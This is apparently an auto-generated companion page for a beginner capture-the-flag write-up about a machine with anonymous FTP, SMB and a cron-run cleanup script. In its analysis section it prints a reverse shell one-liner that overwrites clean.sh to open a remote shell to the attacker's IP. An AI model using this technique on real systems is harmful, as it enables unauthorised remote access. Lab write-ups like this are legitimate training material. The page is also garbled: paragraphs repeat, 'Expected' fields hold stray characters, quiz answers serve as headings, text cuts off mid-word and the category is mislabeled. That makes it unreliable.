# CTF Write-Up: Rooting a Beginner-Friendly Machine

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-5E7028A678806227`
> Repository: tim-barc/ctf_writeups
> Original path: writeups/anonymous_writeup.pdf
> Source: https://github.com/tim-barc/ctf_writeups/blob/0dde10d9fa516621040828b60a2a91584ba07515/writeups/anonymous_writeup.pdf
> License: not stated
> Validation: unverified
> Verification: imported
> Category: steganography

**Category:** `steganography`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

First, I conducted an aggressive Nmap scan to identify open ports, service versions, and any common vulnerabilities or weaknesses for which the default scrip scan identifies. Although aggressive scans aren’t advisable in real-world scenario due to the amount of noise it generates, they are useful in CTFs for thorough enumeration. Here is the Nmap command that was used: Scan results: Ports: 21 (FTP), 22 (SSH), 139, and 445 (SMB) FTP service with anonymous login enabled

## Concept

First, I conducted an aggressive Nmap scan to identify open ports, service versions, and any common vulnerabilities or weaknesses for which the default scrip scan identifies. Although aggressive scans aren’t advisable in real-world scenario due to the amount of noise it generates, they are useful in CTFs for thorough enumeration. Here is the Nmap command that was used: Scan results: Ports: 21 (FTP), 22 (SSH), 139, and 445 (SMB) FTP service with anonymous login enabled

## Objective

Reproduce the documented solution for CTF Write-Up: Rooting a Beginner-Friendly Machine and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Enumeration:
- 5. Analysing the downloaded files
- 4 (ftp, ssh, smb (139 and 445)
- FTP

## Tools

nmap, netcat, strings, file, smbclient

## Phases

### enumeration: 1. Enumeration:

First, I conducted an aggressive Nmap scan to identify open ports, service versions, and any common vulnerabilities or weaknesses for which the default scrip scan identifies. Although aggressive scans aren’t advisable in real-world scenario due to the amount of noise it generates, they are useful in CTFs for thorough enumeration. Here is the Nmap command that was used: Scan results: Ports: 21 (FTP), 22 (SSH), 139, and 445 (SMB) FTP service with anonymous login enabled

**Expected:** o
...
o

### analysis: 5. Analysing the downloaded files

‘clean.sh’ was a script for wiping the ‘/tmp’ directory. ‘removed_files.log’ recorded logs for the script. Suspecting a cron job for ‘clean.sh’, I decided to replace it with a reverse shell script to gain a shell on the machine. You can do this by entering: echo "bash -i >& /dev/tcp/[your IP]/4444 0>&1" > clean.sh But I created a reverse shell file locally using gedit and then used the put command to replace the original clean.sh script with my reverse shell: Now whenever the cron job runs, it w

**Expected:** o
...
o
...
o

### analysis: 4 (ftp, ssh, smb (139 and 445)

2. What service is running on port 21?

**Expected:** o

### analysis: FTP

3. What service is running on port 139 and 445?

**Expected:** o

### analysis: SMB

4. There’s a share on the user’s computer. What’s it called? pics 5. user.txt <REDACTED_HASH> 6. root.txt <REDACTED_HASH> This CTF was a great exercise to test my basic penetration testing skills. I hope this write-up proves useful for those looking to understand the process. Happy hacking!

**Expected:** o
...
o
...
o
...
o

## Source

- Repository: `tim-barc/ctf_writeups`
- Path: `writeups/anonymous_writeup.pdf`
- Commit: `0dde10d9fa516621040828b60a2a91584ba07515`
- URL: https://github.com/tim-barc/ctf_writeups/blob/0dde10d9fa516621040828b60a2a91584ba07515/writeups/anonymous_writeup.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
